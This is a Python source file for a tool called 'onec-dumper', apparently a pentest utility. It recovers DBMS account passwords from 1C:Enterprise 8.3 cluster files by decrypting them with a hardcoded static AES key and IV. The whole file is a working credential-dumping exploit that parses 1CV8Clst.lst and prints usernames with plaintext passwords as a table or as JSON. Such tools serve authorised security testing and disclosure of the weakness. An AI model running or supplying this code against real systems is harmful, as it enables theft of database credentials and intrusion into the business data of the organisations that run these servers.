#!/usr/bin/env python3
"""onec-dumper - recover DBMS credentials from a 1C:Enterprise cluster file.

1C:Enterprise 8.3 keeps the DBMS account password of every infobase in the
cluster file 1CV8Clst.lst. The value is not hashed, it is encrypted with
AES-128-CBC using a static key and IV that are identical in every 8.3 cluster,
so anyone who can read the file can recover the password offline.

This tool reads the cluster file and prints the stored account, the ciphertext
as written in the file and the recovered plaintext. Nothing is brute-forced.

Examples
--------
    onec_dumper.py 1CV8Clst.lst
    onec_dumper.py 1CV8Clst.lst --json
    onec_dumper.py 1CV8Clst.lst --verbose
    onec_dumper.py --self-test

Author: cleverg0d
License: MIT
"""
from __future__ import annotations

import argparse
import base64
import json
import os
import re
import sys

try:  # pycryptodomex (bundled with NetExec)
    from Cryptodome.Cipher import AES
except ImportError:  # pycryptodome
    from Crypto.Cipher import AES

KEY = bytes.fromhex("7D5A39D625A10A476FAD6AB519C4E092")
IV = bytes.fromhex("6D4A7FD2C4A791B48E4296A6B3CF765D")

B64 = re.compile(r"^[A-Za-z0-9+/]{16,}={0,2}$")
RECORD = re.compile(r"^\{[0-9a-fA-F-]{36},")
DBMS_TAGS = ("MSSQLServer", "PostgreSQL", "IBMDB2", "Oracle")


class Color:
    """ANSI colouring that stays out of the way when the output is piped."""

    enabled = False

    CODES = {
        "bold": "1", "dim": "2", "red": "31", "green": "32", "yellow": "33",
        "blue": "34", "magenta": "35", "cyan": "36", "white": "37",
    }

    @classmethod
    def paint(cls, text: str, *styles: str) -> str:
        if not cls.enabled or not styles:
            return text
        codes = ";".join(cls.CODES[s] for s in styles if s in cls.CODES)
        return f"\033[{codes}m{text}\033[0m"


def setup_color(mode: str = "auto") -> None:
    if mode == "always":
        Color.enabled = True
    elif mode == "never":
        Color.enabled = False
    else:
        Color.enabled = sys.stdout.isatty() and "NO_COLOR" not in os.environ


def short(token: str, keep: int = 10) -> str:
    """Abbreviate a ciphertext for readable output: head<SNIP>tail."""
    if len(token) <= keep * 2 + 8:
        return token
    return f"{token[:keep]}<SNIP>{token[-keep:]}"


def split_fields(line: str) -> list[str]:
    """Split one cluster record into fields, honouring "" escapes."""
    fields: list[str] = []
    cur: list[str] = []
    in_quotes = False
    i = 0
    while i < len(line):
        c = line[i]
        if in_quotes:
            if c == '"':
                if i + 1 < len(line) and line[i + 1] == '"':
                    cur.append('"')
                    i += 2
                    continue
                in_quotes = False
            else:
                cur.append(c)
        else:
            if c == '"':
                in_quotes = True
            elif c == ",":
                fields.append("".join(cur))
                cur = []
            else:
                cur.append(c)
        i += 1
    fields.append("".join(cur))
    return [f.strip() for f in fields]


def decrypt(token: str) -> tuple[bytes, str, str | None]:
    """Return (ciphertext, plaintext, password) for one stored value."""
    ct = base64.b64decode(token + "=" * (-len(token) % 4))
    if len(ct) % 16:
        raise ValueError(f"ciphertext is not a multiple of 16 bytes ({len(ct)})")
    raw = AES.new(KEY, AES.MODE_CBC, IV).decrypt(ct)
    text = raw.decode("utf-8", errors="replace").replace("\ufffd", "")
    m = re.search(r'"([^"]*)"', text)
    return ct, text, (m.group(1) if m else None)


def parse_cluster_file(path: str) -> list[dict]:
    """Extract every stored DBMS credential from a cluster file."""
    entries: list[dict] = []
    with open(path, "r", encoding="utf-8", errors="replace") as fh:
        for lineno, raw in enumerate(fh, 1):
            line = raw.rstrip("\n")
            if not RECORD.match(line):
                continue
            if not any(tag in line for tag in DBMS_TAGS):
                continue
            # {guid,"name","descr","DBMS","DBSrvr","DB","DBUID","pwd64","connstr",...}
            fields = split_fields(line)
            if len(fields) < 8 or not B64.fullmatch(fields[7]):
                continue
            entries.append(
                {
                    "line": lineno,
                    "infobase": fields[1],
                    "dbms": fields[3],
                    "db_server": fields[4],
                    "database": fields[5],
                    "db_user": fields[6],
                    "ciphertext": fields[7],
                }
            )
    return entries


def recover(entries: list[dict]) -> list[dict]:
    out = []
    for e in entries:
        try:
            ct, text, password = decrypt(e["ciphertext"])
        except Exception as exc:  # malformed value, keep going
            e["error"] = str(exc)
            out.append(e)
            continue
        if not password:
            continue  # empty password field, nothing stored
        e.update(password=password, plaintext=text, hex=ct.hex().upper(), size=len(ct))
        out.append(e)
    return out


def render_table(rows: list[dict], verbose: bool, redact: bool = False) -> None:
    def shown(pwd: str) -> str:
        if not redact:
            return pwd
        # keep it recognisable but unusable: first two chars plus fixed-width stars
        return (pwd[:2] + "*" * 8) if len(pwd) > 2 else "*" * 8

    p = Color.paint
    rule = p("=" * 108, "cyan")
    print(rule)
    print(p("1C:Enterprise cluster file - recovered DBMS credentials", "bold", "cyan"))
    print(rule)
    print(f"AES-128-CBC  key={p(KEY.hex().upper(), 'yellow')}  iv={p(IV.hex().upper(), 'yellow')}")
    print(p("Recovered, not brute-forced: the key and IV are static in the 1C 8.3 file format.", "dim"))
    print()
    print(
        p(f"{'Infobase':32} {'DB user':14} {'Password':28}", "bold")
        + p("Ciphertext", "bold", "dim")
    )
    print(p("-" * 108, "cyan"))
    for r in rows:
        name = p(f"{r['infobase']:32}", "cyan")
        if "password" not in r:
            print(f"{name} {r['db_user']:14} {p(f'{chr(60)}error{chr(62)}:28', 'red')} {r.get('error', '')}")
            continue
        user = p(f"{r['db_user']:14}", "magenta")
        pwd = p(f"{shown(r['password']):28}", "bold", "red")
        token = p(short(r["ciphertext"]), "dim")
        print(f"{name} {user} {pwd} {token}")
    print(p("-" * 108, "cyan"))
    total = sum(1 for r in rows if "password" in r)
    print(p("Credentials recovered: ", "bold") + p(str(total), "bold", "green"))
    if verbose and rows:
        r = next((x for x in rows if "password" in x), None)
        if r:
            print()
            p = Color.paint
            print(p(f"Step by step for '{r['infobase']}':", "bold", "cyan"))
            print(f"  1. value in file  : {p(r['ciphertext'], 'yellow')}")
            print(f"  2. base64 -> bytes: {p(str(r['size']) + ' bytes', 'yellow')}")
            print(f"  3. same bytes hex : {p(r['hex'], 'yellow')}")
            esc = repr(r["plaintext"])
            if redact or r["password"] not in esc:
                head, sep, tail = esc.partition(r["password"])
                if sep:
                    head = head + shown(r["password"])
                    line = p(head, "green") + p(tail, "green")
                else:
                    line = p(esc, "green")
            else:
                head, sep, tail = esc.partition(r["password"])
                line = p(head, "green") + p(sep, "bold", "red") + p(tail, "green")
            print(f"  4. AES-128-CBC    : {line}")
            print("  5. meaning        : " + p('<id>,"<password>"', "dim"))
    print()


def self_test() -> int:
    """Check key/IV handling against a known, synthetic pair."""
    token = "FpLGfohxF3izj/hHGO8vph+fBe/sHBcND8XXArP1Fow="
    ct, text, pwd = decrypt(token)
    ok = pwd == "Demo-Pa55w0rd" and len(ct) == 32
    verdict = Color.paint("OK", "bold", "green") if ok else Color.paint("FAILED", "bold", "red")
    print(f"self-test: {verdict} ({pwd!r})")
    return 0 if ok else 1


BANNER = r"""
     ██████╗ ███╗   ██╗███████╗ ██████╗
    ██╔═══██╗████╗  ██║██╔════╝██╔════╝
    ██║   ██║██╔██╗ ██║█████╗  ██║
    ██║   ██║██║╚██╗██║██╔══╝  ██║
    ╚██████╔╝██║ ╚████║███████╗╚██████╗
     ╚═════╝ ╚═╝  ╚═══╝╚══════╝ ╚═════╝
            d u m p e r  by  cleverg0d
"""


def main() -> int:
    ap = argparse.ArgumentParser(
        prog="onec-dumper",
        description="Recover DBMS credentials from a 1C:Enterprise cluster file (1CV8Clst.lst)",
        epilog="Author: cleverg0d",
    )
    ap.add_argument("file", nargs="?", help="path to 1CV8Clst.lst")
    ap.add_argument("--json", action="store_true", help="print JSON instead of a table")
    ap.add_argument("--verbose", "-v", action="store_true", help="show the decryption steps")
    ap.add_argument("--redact", action="store_true", help="mask passwords, for public screenshots")
    ap.add_argument("--self-test", action="store_true", help="check the key/IV handling and exit")
    ap.add_argument(
        "--color",
        choices=("auto", "always", "never"),
        default="auto",
        help="colourise the output: auto detects a terminal, default: auto",
    )
    args = ap.parse_args()
    setup_color(args.color)

    if not args.json:
        print(Color.paint(BANNER, "cyan"))

    if args.self_test:
        return self_test()
    if not args.file:
        ap.print_help()
        return 2

    try:
        entries = parse_cluster_file(args.file)
    except FileNotFoundError:
        print(Color.paint(f"error: file not found: {args.file}", "bold", "red"), file=sys.stderr)
        print(Color.paint("hint: pass the path to 1CV8Clst.lst, for example: onec-dumper /path/to/1CV8Clst.lst", "dim"), file=sys.stderr)
        return 1
    except PermissionError:
        print(Color.paint(f"error: permission denied: {args.file}", "bold", "red"), file=sys.stderr)
        print(Color.paint("hint: run as a user that can read the file, nothing is written to it", "dim"), file=sys.stderr)
        return 1
    except IsADirectoryError:
        print(Color.paint(f"error: that is a directory, not the cluster file: {args.file}", "bold", "red"), file=sys.stderr)
        return 1
    except OSError as exc:
        print(Color.paint(f"error: cannot read {args.file}: {exc.strerror or exc}", "bold", "red"), file=sys.stderr)
        return 1

    if not entries:
        print("No infobase records with a stored password found in this file.", file=sys.stderr)
        return 1

    rows = recover(entries)
    if args.json:
        print(json.dumps(rows, ensure_ascii=False, indent=2))
        return 0
    render_table(rows, args.verbose, args.redact)
    return 0


if __name__ == "__main__":
    sys.exit(main())
